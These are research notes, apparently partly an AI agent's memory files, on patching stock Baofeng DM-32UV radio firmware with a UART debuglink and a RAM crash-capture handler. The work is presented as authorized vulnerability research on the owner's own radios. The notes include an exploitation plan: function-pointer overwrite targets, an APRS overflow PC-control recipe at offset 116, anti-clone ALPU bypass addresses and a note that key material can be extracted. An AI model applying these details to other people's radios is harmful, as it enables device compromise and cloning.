- **C: trace the first check at runtime** (breakpoint at app entry, single-step the 0x101b4 check) to learn
  the algo/range/storage for A or B. ← the concrete next step either way.
All three need RE'ing the check function (tractable with the QEMU step oracle). This anti-tamper is itself a
notable finding for the disclosure (it's the mitigation any firmware-instrumentation attack must defeat).

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--key-filerecipe-pointers"></a>
#### Key file/recipe pointers
- Image: `emu/fw/GD25080ETIG.BIN`; QEMU compose: `dm32uv-qemu-work/build032.py` → `run032/{boot,iram,sram}.bin`.
- Boot+gdb: `-M dm32 -cpu ck803 -L qemu/pc-bios -serial stdio -gdb tcp::1237`, env `DM32_ADC_CH2=0x3ff
  DM32_SPINOR=<datachip>`, `-device loader,file=iram.bin,addr=0x10000` + `sram.bin,addr=0x18000000`; boot ~32 s.
- gdb driver: `scratchpad/qemu_poke.py` (RSP: interrupt='?', rmem/wmem, cont), `idle_sampler.py`,
  `step_trace.py`. Toolchain: `~/opt/csky-elf/bin/csky-elf-*`.


---

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md"></a>
## Firmware/modded_stock_debuglink/dbg2/README.md

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md--dbg2-debuglink-v2-for-the-stock-dm-32uv-firmware-032"></a>
### dbg2: debuglink v2 for the stock DM-32UV firmware .032

Authorized research on the owner's own DM-32UV radios (C-SKY CK803S, µC/OS-III, DM32.01.01.032).

dbg2 replaces the v1 debuglink (`../patch_dm32_032_debuglink.py`, ping/peek/poke only) and folds in the
`ram_backtrace_patch` fault capture. Everything is driven over the same UART0 cable as v1:

- **Memory and registers:** peek/poke, typed reads and writes, register/value lists, read-modify-write,
  CRC32 of a range. Bad addresses come back as an error (exception vector + offset) instead of crashing
  the radio.
- **Fault capture:** the CPU exceptions that stock spins on are redirected. A fault writes a record with
  the registers, EPC/EPSR, the current task's TCB, the interrupted ISR frame and up to 58 stack words, and
  the radio keeps answering the debuglink. The record survives a reset as `prev`. The host turns it into a
  backtrace whose call sites are checked against the firmware image.
- **Memory watches:** 8 slots compare RAM ranges against a shadow copy, either on every OS tick (ISR,
  exact interrupted frame) or at every critical-section entry (task context). LOG logs every change.
  ONESHOT keeps the pre-image after the first change. FREEZE stops the radio with a full record, so you
  can inspect it and resume. DIFF and SHADOW show the pre- and post-corruption state.
- **Halt/resume** and a **watchdog reset** that puts the RF section in a safe state first.

Status: built, and tested end to end in dm32uv-qemu (119/119 checks). **Not flashed or tried on a real
radio yet.**

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md--files"></a>
#### Files

| path | what |
|---|---|
| `src/dbg2_layout.h` | RAM map, protocol, flags, stock .032 addresses. Shared by C, asm and (mirrored) the host |
| `src/dbg2_entry.S` | trampoline, boot hook, tick trampoline, fault entry, probe window, RAM reset routine, test faults |
| `src/dbg2.c` | frame parser, commands, records, event ring, watch engine, UART claim, boot init |
| `src/link.ld` | one flash section at 0x030e1080; no .data/.bss allowed |
| `build.py` | builds `build/dbg2_blob.bin` and `dbg2_manifest.json`; enforces size, PIC reset code, frame sizes; stamps the build id |
| `patch_dm32_032_dbg2.py` | stock .032 → patched app-region (and full) image, with byte checks |
| `host/dbg2.py` | host client and CLI (pyserial; `socket://` for QEMU) |
| `tests/qemu_e2e.py` | end-to-end test in dm32uv-qemu (QEMU-only image composed in a temp directory) |
| `tests/check_layout.py` | host constants == header == manifest |

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md--build-patch-flash"></a>
#### Build, patch, flash

```bash
python3 build.py
```

```bash
python3 patch_dm32_032_dbg2.py /path/to/GD25080ETIG.BIN --full
```

The patcher accepts the full 1 MB stock dump (md5 f73bda3c) or the stock app region (md5 a44ffb38); both
give the same image. Current build: `out/DM32_032_dbg2_56a12e4f_app.bin`, md5 `c366c660f1104b66af0981713bd3a0ec`.
Only the file named after the current build id (in `build/dbg2_manifest.json`) is current; other files in
`out/` are from earlier builds.

It makes three edits, and nothing else:

1. crt0 `bsr main` at flash 0x00c074 → `bsr _dbg_boot` (one-time init before `main`)
2. idle-loop `bsr OSTimeGet` at flash 0x0c0a26 (IRAM 0x1024e) → `bsr _dbg_tramp` (same hook site as v1)
3. the blob into the free 0xFF area at flash 0x0e1080 (≈10.4 KB used of 28 KB, below the codec slot at 0x0e8000)

Before writing anything it checks the input hash (`--force` skips only that check) and the exact stock
bytes the blob depends on. Those are crt0, CPU_IntDisMeasStart, the IRQ entry and its 0x44-byte frame,
the tick-hook caller, OSTimeGet, the OS literal pool and the vector-table spins. It also checks that the
blob area is free and that no stock literal points into 0x50000..0x57fff. After patching it confirms that
only those three ranges changed and that both `bsr`s decode to their targets.

Flash only with the owner's OK, only via rfoundry (skill `dm32-flashing`), app region only:

```bash
python3 -m rfoundry flash out/DM32_032_dbg2_56a12e4f_app.bin --board dm32 --route bootloader --codec merge --stock /path/to/GD25080ETIG.BIN --port /dev/cu.usbserial-83420
```

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md--host-client"></a>
#### Host client

```bash
python3 host/dbg2.py info
```

Every reply is checksum-verified and idempotent requests are retried. `--fw` (default: the newest
`out/*_app.bin`) gives call-site-validated backtraces. `--json` gives machine-readable output.
The port is opened with RTS/DTR low because the Digirig keys PTT on RTS.

| command | what |
|---|---|
| `ping`, `info`, `regs` | liveness; full state; control registers + critical-section context + OS words |
| `peek A N [-o f]`, `poke A HEX` | bytes (chunked at 240 B) |
| `readw A [N] -w 1/2/4`, `writew A V.. -w` | typed accesses |
| `rdlist A[:w] .. --preset os/uart0/wdt/dbg` | register/value pairs; a faulting entry reports its vector |
| `modify A CLR SET -w`, `crc A N [--fw-compare]` | read-modify-write; CRC32 (zlib) of a range |
| `fault [cur/prev]`, `fault-clear`, `fault-ctl restore/install/test N` | records + backtrace; vector control; self-test faults |
| `watch set S A LEN --tick/--crit --mode log/oneshot/freeze [--force]` | arm a watch (word aligned; RAM only unless `--force`) |
| `watch list/events [--follow]/diff S/shadow S/snap S/clr S/all/pause/resume` | inspect the change log, pre-image vs live |
| `halt`, `resume`, `reset [--wait s]` | stop at the next critical-section entry; continue; watchdog reset |
| `config KEY [V]`, `quiet TICKS`, `report -o f.json` | tuning; give the port to stock for a while; everything to JSON |

Typical corruption hunt: set a FREEZE watch on the structure that gets smashed. Use `--crit` for
task-level writers and `--tick` for writers you need to catch in ISR context. Reproduce the bug, then run
`fault` (who, where, backtrace, task, stack headroom) and `watch diff S` (exactly which words changed, old →
new). Then `resume`, or `watch snap S` to re-arm.

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md--how-it-works"></a>
#### How it works

**Contexts.**

- **Trampoline slow path:** the idle `bsr` lands in `_dbg_tramp` at every outermost critical-section entry
  (IE=0). It costs 9 instructions when idle. It takes the slow path, on a private 2 KB stack, only when
  EE=1, IE=0 and either a UART byte is waiting or a hook flag is set.
- **Tick hook** (`OS_AppTimeTickHookPtr`): installed after the OS's first tick, because OSInit clears the
  pointer, and kept installed. It runs with EE turned on, so faults inside it are recoverable. Any hook
  stock had installed is tail-called with stock's own PSR and stack.
- **CPU faults** go to `_dbg_fault_entry`. It never touches the faulting SP, so a smashed or pivoted stack
  is still captured. The cost is that r13 is not recoverable, and records flag it.

**Probes.** Every debuglink memory access runs inside `[_probe_begin, _probe_end)`. A fault there resumes
at `_probe_fail` with the vector recorded.

**RAM.** dbg2 uses 0x50000..0x57fff, which nothing in stock references. The persist header, two fault
records and the 64-entry event ring are validated (magic + CRC) and survive a warm or watchdog reset. A
cold power-up's noise is detected and cleared. A canary fill reports any foreign writer in INFO.

**UART0 claim (new in v2).** Stock enables UART0 RX interrupts about 1 s after boot. Its CPS receive ISR
(IRAM 0x2cbf4) then drains every byte that arrives while interrupts are enabled. In QEMU that lost about
17% of v1-style requests. The first valid frame now claims the port: the RX and line-status IRQ enables are
cleared, and the tick hook clears them again if stock sets them back. The claim is released after
`claim_idle` ticks without a frame (default 6000, about 60 s), on `quiet`, or on `config uart_claim 0`.
On release, the enables stock wanted are restored, so CPS programming works again. IER/THR are never
touched while LCR.DLAB=1. Result in QEMU: 300/300 requests with no retries.

**Wire format** (v1 compatible; PING still answers `UCOS-DBG1`):

- request: `A5 5A cmd lenLE payload sum8(cmd..payload)`
- reply: `5A A5 cmd status lenLE payload sum8(cmd..payload)`

Payload is at most 512 B. A frame streams with IRQs masked, at about 87 µs/byte.

**Backtrace.** The host lists pc, lr (marked stale if lr points back into the current function), then
every captured stack word that is a code address directly after a `bsr`/`jsr` in the image. A frame is
marked `[chain ok]` when the caller's `bsr` targets the function that contains the previous frame. Task
names, priority and stack bounds come from the TCB. SP below StkBase is reported as **STACK OVERFLOW**,
and SP below StkLimit as **STACK LOW**.

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md--testing"></a>
#### Testing

```bash
python3 tests/qemu_e2e.py
```

This builds a **QEMU-ONLY** image in a temp directory, adding the ALPU-MP bypass at 0x0c741e and the hwbind
word at 0xb10c; neither may ever reach a radio. It boots with noise-filled RAM and runs 119 checks:

- link robustness: bad checksum, junk, timeouts
- every command
- MEM_FAULT on unmapped reads
- UART claim, release and re-masking
- LOG, ONESHOT and FREEZE watches on both scan paths, with pre/post diff and the shadow pool
- manual halt and resume, with a task-decoded record
- test faults 1/3/4/5 (trap, PC = 0xDEADBEEE, bad load, divide by zero): captured with backtrace; then
  reset; the record and event ring survive as `prev`

Not covered by QEMU:

- **Misaligned access.** The emulator does not trap a misaligned `ld.w`; the CK803S with PSR.MM=0 should
  raise vector 1 (test fault 2).
- **The real reset path.** The model treats WDG_OT_LOAD_L as read-only, as the datasheet does, so the 1 ms
  bite falls back to its ~60 s default. The test speeds up the emulated watchdog clock. RadioFoundry's
  restart writes OT_LOAD_L on hardware, so the sequence is expected to take about 20 ms there, but this is
  unverified.
- **Real timing,** and stock behaviour that QEMU doesn't model (RF, CPS sessions).

<a id="doc-firmware-modded-stock-debuglink-dbg2-readme-md--caveats"></a>
#### Caveats

- While the port is claimed, stock CPS programming over UART0 is off. Use `quiet`, `config uart_claim 0`,
  or wait out the idle timeout.
- Watch scans read live memory directly. `--force` on MMIO can have read side effects, and a fault there is
  captured as an in-debugger fault.
- `reset` arms a 32 s watchdog for the next boot. dbg2's boot code disarms it (counted as `wdt fixups`).
- The repo README's OS_TCB offsets (NamePtr @+0x34, StkBase @+0x38, Entry @+0x3c) are off by 0x14. Live
  .032 TCBs use the standard µC/OS-III layout: StkLimit @+0x08, NamePtr @+0x20, StkBase @+0x24,
  Entry @+0x28, Prio @+0x37, StkSize @+0x38.


---

<a id="doc-firmware-modded-stock-debuglink-dm32-stock-debuglink-patch-md"></a>
## Firmware/modded_stock_debuglink/dm32-stock-debuglink-patch.md

---
name: dm32-stock-debuglink-patch
description: "Patching the STOCK DM-32 firmware binary to inject a debuglink (peek/poke/ping) + function-hijack a periodic routine, so the real stock runs with a memory oracle"
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-12-01T06:50:11.255Z
---

**REPRODUCER (2026-12-01):** `~/Documents/dm32_mi_research/patch_dm32_032_debuglink.py` — standalone, blob
base64-embedded. Takes stock .032 (gates on md5 f73bda3c / app-region md5 a44ffb38), applies the ONLY two
live edits (bsr @flash 0xc0a26 82e16fdf→86e11987; 681B blob @flash 0xe1080), emits the app-region image and
self-verifies it == the on-radio md5 **5585b631** (sha b0bcb27a). Confirmed bit-identical to
`m7ocm_mods/real_patched_032_app.bin` from both full-dump and app-region input. NO integrity-NOPs / NO hwbind
(those are QEMU-only; the diff proves the live image is just blob+bsr). Flash via `rfoundry ... --route
bootloader --codec merge`. See [[dm32-gadget-scan]].

Owner's request (2026-11-30): patch the **real stock binary** (`emu/fw/GD25080ETIG.BIN`, 1 MB XIP @0x03000000)
to inject a tiny peek/poke/ping debuglink + function-hijack a periodic stock routine to service it, then flash
the real radio — so every exploit primitive fires on the GENUINE firmware with the oracle the stock lacks
(kills the testbed-vs-stock fidelity question). This is the gold standard vs the µC/OS testbed
([[dm32-exploit-primitives-ucos]], [[dm32-fd6818-rf-rx]]).

**FEASIBLE — four load-bearing facts confirmed (full design: `~/Documents/dm32_mi_research/STOCK_DEBUGLINK_PATCH.md`):**
1. **Free flash**: 126,848 B of 0xFF at XIP **0x030e1080** (flash off 0xe1080), above the boot-stub IRAM copy
   (LOAD_SRC 0x030c07d8, ends ~0x030df804). Handler needs <1 KB.
2. **UART0 free**: UART0 @0x14030000 (DW APB: THR/RBR+0, LSR+0x14 DR=0x01/TEMT=0x40, LCR+0x0C, DLL+0/DLH+4).
   Stock app makes ~ZERO literal-pool refs to 0x14030000 (only 5 `0x14xx0000` base words in the whole app,
   none UART0) + no firmware UART text → debuglink can OWN UART0, no CPS contention (CPS likely USB-CDC).
   Confirm with a runtime watch. Same UART the testbed dbglink + flash_self.py use on the real cable.
3. **Hook point** (empirical): idle/main loop sits in IRAM 0x1018c–0x101a0 (~77% PC residency) and repeatedly
   calls flash fn **0x0306c12c** (prologue `push {…,r15}`=halfword 0x14d1, called from 0x1024e). Flash-resident
   → patch image directly. Detour = 4-byte branch @0x6c12c → stub in free flash {save regs; poll handler;
   restore; run displaced prologue insns; branch 0x0306c132}. (0x3c78=rts confirmed.)
4. **Validate in QEMU first** (zero radio risk): build patched boot.bin → boot `-M dm32` (screen must still
   render, nonblack≈12537) → `-serial tcp::PORT,server` + connect dbglink.py → verify ping/peek/poke, cross-
   check peek vs gdb `m`. Only then flash real (owner present). Bootloader 0x03000000–0x0300BFFF untouched =
   recovery; QEMU-only hwbind patch (flash 0xB10C) NEVER on a real radio.

**REUSABLE UNBLOCK — QEMU gdb as a ground-truth disassembler (beats the objdump C-SKY parity wall):**
The csky objdump linear sweep mis-parses variable-length code (hides real insns as `.long`) — this stalled
the drain-caller RE. Instead drive the QEMU `-M dm32` gdb stub and **single-step** to get exact instruction
boundaries + bytes. Halt quirk: `?` halts a target free-running SINCE BOOT (NOT raw 0x03); after an explicit
`c` the stub ignores `?` → robust driver = **reconnect per sample** (`?` → read `p48`/`g` → `D` detach-resume
→ close) or step with `s` after one `?`. Boot recipe + driver scripts (`qemu_poke.py`, `idle_sampler.py`,
`step_trace.py`) in STOCK_DEBUGLINK_PATCH.md. See [[dm32-screen-poc-qemu]] (same emulator).

**BUILD + QEMU-TEST (2026-11-30): handler built & correct; BLOCKED by stock anti-tamper.**
- Handler+trampoline built (`scratchpad/stockdbg/`: handler.c streaming ping/peek/poke, tramp.S, blob.bin 681B
  @0x030e1080; tramp = save r0-r3/r15 → `bsr hook` → restore → `movih/ori r13=0x0306c12c; jmp r13`). Injection
  mechanism validated (`compose_patched.py`: blob@0xe1080 + retarget bsr@0xc0a26 82e16fdf→86e11987, flows to IRAM).
- **BLOCKER = pervasive multi-layer SELF-INTEGRITY check**: ANY 1-byte app change (even a bit-flip at 0x96246)
  → app dead-spins at a `br .` panic (e.g. 0x169d4), blank screen, never boots. 128-bit digest seen on stack
  (5a46b399 f6ce9896 f3b5bca9 c0222cc3). Branch-scanned the IRAM: **19 `br .` panic spins** (0x101b4..0x29b62)
  + ~12 branches to them incl. a dispatch cluster 0x16c7a–0x16c98 (interleaved `bsr panic; br;`) and an early
  check (3× bsr→0x101b4 @0x101cc/0x102a2/0x10316). NOPing panic-branches = whack-a-mole (hit 0x16184 then
  0x16c9e). Clean fix = make checks PASS: (A, recommended) recompute+rewrite the stored hashes for the patched
  image; (B) neutralize the common hash-compare; (C) trace the 0x101b4 check at runtime to get algo/range/
  storage. All need RE'ing the check fn (tractable via the QEMU step oracle). The anti-tamper is itself a finding.
- QEMU gdb halt driver refinements: port :1237, boot ~32s; `?` halts only a since-boot free-running target
  (after an explicit `c` it ignores `?`) → reconnect per sample, or `s` to single-step after one `?`. `nop`=036c.
  Breakpoints (Z0) WORK; read-watchpoints (Z3) accepted but don't fire on the flash reads.

**2026-11-30 BREAKTHROUGH — the "integrity check" is the ALPU-MP ANTI-CLONE AUTH, not a firmware hash.**
Found via the awkaplan/dm32uv-re repo (cloned at `dm32uv-qemu-work/dm32uv-re/`, 3,500+ named fns, symbol map
`tools/link/dm32_stock_symbols.ld`). The spin cluster = `alpu_boot_sem_create_and_auth_init`(0x15d8c),
`alpu_auth_gate_3retry`(0x16bdc), `alpu_challenge_response_auth`, `alpu_block_cipher`, `assert_null_ptr_spin`
(0x101b4). `alpu_auth_gate_3retry` does the I2C nonce→challenge handshake 3× (nonzero=fail); 3 fails →
`lcg_rand_next`(0x0306fea4, the UNSEEDED rand LCG mult 0x41c64e6d/incr 0x3039 — SAME as [[dm32-mi-rand-flaw]])
picks a jump-table panic (deterministic since rand unseeded). In QEMU there's no ALPU chip → handshake fails →
spin. NOT a firmware hash; a 1-byte flip "tripped" it only because QEMU lacks the chip. **ALPU KEY material (the
custom block cipher's key/S-box tables) IS in internal flash** (alpu_block_cipher reads iRam0001f2c8/f2cc +
PTR_DAT_0001f2d0, boot-stub-copied from flash) — extractable from the dump; the chip holds the matching secret.
- The dm32uv-re project already bypasses ALPU for QEMU via `compose_qemu_image.py` = 3 QEMU-only patches
  (ALPU-bypass SECTOR swap @0xc6000, auto-poweroff NOP @0x1bde0, hwbind @0xb10c). My build032.py applied only
  hwbind → that's why patched images spun. **These QEMU-only patches are calibrated for the DP570UV/.048 base,
  which ≠ the user's dump.** NEVER flash the ALPU-bypass to a real radio (anti-clone is load-bearing on HW).

**VERSION LANDSCAPE (critical):** user's dump `GD25080ETIG.BIN` = **DM32.01.01.032** (1MB raw flash; all my
debuglink work/addresses are .032). dm32uv-re symbol map = **.048**. User is flashing **DM32.01.01.049_no_check_ALPU.bin**
(community mod, M7OCM/DM-32UV repo @branch Mods; downloaded to `~/Documents/dm32_mi_research/m7ocm_mods/`,
md5 a27405c6…, 869688B). That .049 has ALPU DISABLED → clears the blocker on the REAL radio.
- The .049 file is NOT drop-in raw flash: starts with magic **"BFUV32-V2"**, crt0 not at 0x1000/0xc000,
  0xb000 holds code (not the per_unit_sector) → packaged differently; payload is RAW (unencrypted) C-SKY.
- Firmware raw-flash layout (dm32uv-re `specs/ksy/dm32_firmware_image.ksy`): CPU=0x03000000+off; image_header@0,
  entry_region@0x1000, **per_unit_sector@0xb000 (PER-RADIO hwbind — never use another radio's)**, app_region@0xc000.

NOTHING FLASHED; real radio + testbed untouched. Debuglink handler+trampoline (version-independent peek/poke) is
BUILT (`scratchpad/stockdbg/`); the hook bsr / blob-free-region / trampoline target are .032-specific → must be
RE-DERIVED for .049. Cleanest real-radio path: after the user flashes .049-no-ALPU, DUMP the radio's raw flash
(correct per_unit_sector) and patch THAT. Alternatively RE the BFUV32-V2 packaging to extract raw flash now.

**FLASHING THE DM-32: use `python3 -m rfoundry flash`, NOT stubtool** — see skill [[dm32-flashing]].
`cd open25/build/upstream/tools/rfoundry; python3 -m rfoundry flash <img> --board dm32 --route auto --codec keep
--stock emu/fw/GD25080ETIG.BIN --port /dev/cu.usbserial-83120 --dry-run` (dry-run first). `--route auto` = stub
route if RadioFoundry is running (no power-cycle), else bootloader/update mode (power-cycle+PTT+SK1). stubtool/
flash_self/reflash catch the boot ROM only at power-on → fragile, kept failing. `cps_*.py` = CODEPLUG tool, not
the firmware flasher. 2026-11-30: couldn't flash (stock radio needs the bootloader route = power-cycle; owner
left) — nothing written. All session .md docs COMMITTED+PUSHED to the research repo (MAVProxyUser/
BAOFENC_MEMORY_CORRUPTION_RESEARCH, main ddf1c55); handoff = `SESSION_HANDOFF_2026-11-30.md`.

**2026-12-01 — DEBUGLINK-ON-REAL-STOCK ACHIEVED + VERIFIED.** Patched .032 flashed to the real DM-32,
booted, oracle live on genuine stock. Verified: PING→UCOS-DBG1; PEEK crt0 0x0300c000=2c 11 01 c0 (stock),
0x030ae720="DM32.01.01.032", blob 0x030e1080=25 14 00 b8.. (mine), bsr 0x030c0a26=86 e1 19 87 (mine);
POKE 0x18007b00 write+readback OK (restored). Handler also unit-tested on host (exact UCOS-DBG1 frame).
KEYS:
- The real ALPU chip PASSES the auth on hardware → **.049-no-ALPU was NOT needed for the real radio**
  (the ALPU spin was QEMU-only, no chip). Flashed the .032 patch (radio's own version) directly.
- **UART0 (debuglink) = /dev/cu.usbserial-83420 on THIS radio** (NOT 83120 like the testbed). Pinging the
  wrong port is why early checks missed. Stock CPS also on 83420 but the idle-loop debuglink intercepts A5 5A.
- Flash cmd: `cd open25/.../tools/rfoundry; python3 -m rfoundry flash m7ocm_mods/real_patched_032_app.bin
  --board dm32 --route bootloader --codec merge --stock emu/fw/GD25080ETIG.BIN --port /dev/cu.usbserial-83420
  --yes --wait N`. rfoundry `image` MUST be the APP REGION ONLY (f[0xc000:0xe8000], XIP 0x0300c000..0x030e8000;
  exclude codec slot @0x030e8000). Enter update mode FIRST (PTT+SK1 → green LED + dark, persistent), THEN flash
  (no timing race). Bootloader 0x0..0xBFFF never touched = recovery. Restore = restore_stock_032_app.bin.
- LESSON: isolate devices — the testbed (on 83120) answered UCOS-DBG1 + its own crt0 (8e ea 11 00) and caused
  a false "it worked"; peek crt0/version to confirm WHICH firmware. rfoundry has no read; verify via debuglink.
- Images in m7ocm_mods/: real_patched_032_app.bin (patched app), restore_stock_032_app.bin (clean), 
  real_patched_032_debuglink.bin (full 1MB). Blob build: scratchpad/stockdbg/ (handler.c, tramp.S, compose_patched.py).

**2026-12-01 — LIVE TARGET SURVEY (peek-only, via the debuglink).** Full writeup:
`~/Documents/dm32_mi_research/DM32_032_LIVE_TARGET_MAP.md`. Tool: `scratchpad/stockdbg/live.py` (peek/poke on 83420).
- µC/OS kernel objects carry a 4-char ASCII type tag @+0: SEMA/FLAG/QUEU/"TMR " (signature). Census: 20 SEMA, 2 FLAG,
  1 QUEU, 2 TMR + TCBs (no tag; Next/Prev-linked ~0x3fb00/0x3e08c/0x3fe10/0x3e964, StkPtr first = stack-pivot target).
- **Best fn-ptr target: OS_TMR.CallbackPtr @obj+0x08 (self-triggering via OSTmr_Task)**: TMR#1 0x3e140=0x03032a68
  (period 10), TMR#2 0x3ebb0=0x03058554 (period 6). Overwrite → runs on next tick.
- SRAM (0x18000000) dispatch tables (writable, code-ptr runs): **0x18000804 x147** (0x0301xxxx handlers), 0x18000a84 x3,
  0x18000ab8 x18, 0x18000b10/b38 x8. IRAM dispatch table 0x39058 x10. ALPU rand-panic dispatch @0x18000e8c ("decoder";
  entries=panic sites 0x16c7a..0x16c9e). OS_Q/SEM/FLAG PendLists = corrupt-on-post targets.
- Delivery: bug#2 WWW → write a TMR CallbackPtr or a 0x18000804 entry → PC control; bug#1 → saved-r15. Addresses are
  .032-live on THIS radio (.048 symbol map is version-shifted). NOTE: nothing was poked (survey only).


---

<a id="doc-firmware-ram-backtrace-patch-ram-backtrace-notes-md"></a>
## Firmware/ram_backtrace_patch/RAM_BACKTRACE_NOTES.md

<a id="doc-firmware-ram-backtrace-patch-ram-backtrace-notes-md--ram-backtrace-patch--the-fault-handler-register-dump"></a>
### RAM backtrace patch — the fault-handler register dump

A **RAM-only** crash oracle for the stock .032 radio: when the CPU takes an exception, it captures the
full register state (a backtrace-like snapshot — PC/return/stack + r0-r15) to a fixed RAM address that
can then be read back over the debuglink. **Nothing is flashed** — it is poked into RAM over the
debuglink and wiped by a power-cycle. It is the measurement tool behind the on-radio overflow work
(it is what proves, or disproves, PC control). Authoritative spec: `dm32-fault-handler-regdump.md`
(same folder). Validated 2026-12-02.

Prerequisite: the modded stock+debuglink image (peek/poke/ping) must be running — see
`../modded_stock_debuglink/`. The debuglink handler's `hook()` (@0x030e1108) is reused from inside the
fault so the host can read the capture even while the radio is halted in the handler.

<a id="doc-firmware-ram-backtrace-patch-ram-backtrace-notes-md--mechanism"></a>
#### Mechanism
1. **Vector table is in RAM and writable.** VBR = `0x10000`; the C-SKY exception vectors live there and
   can be poked. (No flash write needed to redirect a vector.)
2. **Install the handler in free RAM.** A ~76-byte handler is poked to **`FH_AT = 0x43800`**.
3. **Repoint the spin vectors.** Vectors **1–31 are redirected to `0x43800`**, *skipping vector 7*
   (which is live code in normal operation). Any of those exceptions now lands in the capture handler
   instead of the default spin.
4. **Capture on fault.** The handler writes the saved CPU state to the **capture buffer `0x43400`**:
   | offset | field |
   |---|---|
   | `+0x00`..`+0x30` | r0–r12 |
   | `+0x34` | r15 (link / return) |
   | `+0x38` | SP |
   | `+0x3c` | **EPC** (faulting PC) |
   | `+0x40` | EPSR |
   | `+0x44` | PSR (bits 16-23 = exception vector number) |
   | `+0x48` | marker `0xFA17EDFA` (set = a capture is present) |
5. **Read it back.** From inside the fault the handler services the debuglink, so the host peeks
   `0x43400` to recover the dump. Marker present ⇒ a CPU exception occurred; `EPC` is where.

<a id="doc-firmware-ram-backtrace-patch-ram-backtrace-notes-md--proven-behavior"></a>
#### Proven behavior
- `jmp 0xDEADBEEF` → captured **EPC = 0xDEADBEEE** (PC control demonstrated end-to-end).
- An unmapped instruction fetch → **vector 8** (in PSR).
- A controlled overflow that redirects saved r15 to X → EPC == X (this is how PC control is *measured*,
  not assumed).

<a id="doc-firmware-ram-backtrace-patch-ram-backtrace-notes-md--scope--limits-important-for-honest-results"></a>
#### Scope / limits (important for honest results)
- Catches **CPU exceptions only** (unmapped fetch, illegal insn, misaligned, etc.). It does **NOT**
  catch a **task-level hang** — a frozen display task with the idle loop still alive produces **no**
  exception and therefore **no** EPC. That case needs the *display-task liveness oracle* (free-running
  UI RAM counters), not this handler. (This is why the 2026-12-02 APRS sweeps used both oracles.)
- RAM-resident: a battery pull / power-cycle clears the handler, the vectors, and the capture buffer.
- `handler_test.c` (same folder) is the host-side test for the debuglink handler the capture reuses.


---

<a id="doc-firmware-ram-backtrace-patch-dm32-fault-handler-regdump-md"></a>
## Firmware/ram_backtrace_patch/dm32-fault-handler-regdump.md

---
name: dm32-fault-handler-regdump
description: RAM-installed register-dump/backtrace fault handler for stock DM-32 .032 debuglink (VALIDATED) — the crash oracle that MEASURES PC control
metadata:
  node_type: memory
  type: project
  originSessionId: 7fe117e1-5c68-45db-b27e-ff505021e2b9
  modified: 2026-12-02T16:31:40.784Z
---

**VALIDATED 2026-12-02 on instrumented stock .032 (Radio A).** Added register-dump ("see all the
registers + the faulting PC") to the peek/poke/ping debuglink — the oracle that turns a crash from
"ping died, infer" into a MEASURED faulting PC. Installed entirely over the debuglink in RAM (NO flash),
reboot-recoverable. Extends [[dm32-stock-debuglink-patch]]; the crash oracle for [[dm32-stock-aprs-overflow]]
bug#1 PC-control and any fault.

**CK803S exception model (live):** `VBR = 0x00010000` (vector table in **RAM → pokeable**). 64 entries,
entry i @ `VBR + i*4`: [0]=reset(0x0300c000); [1..31]=CPU exceptions (stock = `br .` spins at 0x0300c07e+,
`00 04` = spin = the hard-lock; **EXCEPTION: vec7 → 0x0300c08c = real code, LEAVE ALONE**); [32..63]=IRQ
dispatch (0x0001064a, **leave alone**). **An unmapped INSTRUCTION FETCH raises vector 8** (not 1/2/4 —
that guess failed first; PSR_VEC lives in PSR bits16-23). `jmp`/`rts` to an odd target → CPU masks bit0, so
EPC = target & ~1.

**Install (RAM, over debuglink):** poke the 76-B handler to **0x43800**, repoint every `br .`-spin vector
1..31 (skip 7) → 0x43800, leave IRQs alone. Handler (ends in a loop, never returns): saves r0..r12 →
0x43400+0x00..0x30, r15 → +0x34, SP(r14) → +0x38, **EPC(cr4) → +0x3c** (faulting PC), EPSR(cr2) → +0x40,
PSR(cr0) → +0x44, marker **0xFA17EDFA** → +0x48; sets SP=0x44000 (scratch); then loops `jsr hook`
(**hook() = 0x030e1108**, from a blob rebuild that MD5-matches the live c4055598 — so getb=0x030e10ac,
putb=0x030e10c0, send_status=0x030e10d4, _tramp=0x030e1080) → **services the debuglink FROM INSIDE THE
FAULT** (scheduler is dead at exception level; hook() is pure UART0 poll @0x14030000) → the frame stays
peekable. Validated: `jmp 0xDEADBEEF` → EPC=**0xDEADBEEE**, r0=0xDEADBEEF, PSR_VEC=8, debuglink alive after.

**bug#1 proof recipe:** install handler → fire the RF APRS overflow with an **even** saved-r15 = X
(content offset 116) → the `rts` faults → handler captures **EPC == X == PC control PROVEN** (also r15@+0x34).
Needs DMR RX working first (radio on ch8/145.525/DMR digital/CC1; verify with a peek-checked bug#2 write).

**Caveats:** RAM install is wiped by reboot (recovery = power-cycle); a fault FREEZES the radio into the
serviceable handler loop (screen locks; peek still works) → power-cycle after each capture. For a repeated
length-sweep (each crash reboots), **bake the handler into the flash blob** (patch the crt0 vector-table
source + add the handler to the 681-B blob, reflash via rfoundry) — NOT yet done. Scripts in scratchpad:
`fault_handler.S` (+ `.bin`), `install_fault_all.py`, `trigger_fault.py`, `read_vbr.py`; csky-elf at
~/opt/csky-elf. Debuglink only services while the radio sits IDLE on the home screen (silent in menus / mid-boot
/ unplugged).


---

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md"></a>
## Firmware/writeups/DM32UV_CPS_PROTOCOL.md

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md--dm-32uv-cps-v160--serial-programming-protocol-reverse-engineered"></a>
### DM-32UV CPS v1.60 — serial programming protocol (reverse-engineered)

Source: `BAOFENG_DM-32UV_CPS_v1.60_20260608.zip` (sha256 8541dc78…e095ef895). The installer is a
ZIP-SFX; the CPS proper is entry **16** — a native **MFC/C++ PE32** (no .NET), ImageBase 0x400000.
Reversed with `i686-w64-mingw32-objdump`. Serial = **115200 8N1**, Win32 (CreateFileA/SetCommState/
SetCommTimeouts/WriteFile/ReadFile). Config default in the SFX manifest: comtype=COM, baudrate=115200.

<a id="doc-firmware-writeups-dm32uv-cps-protocol-md--serial-primitives-in-the-cps"></a>
#### Serial primitives (in the CPS)
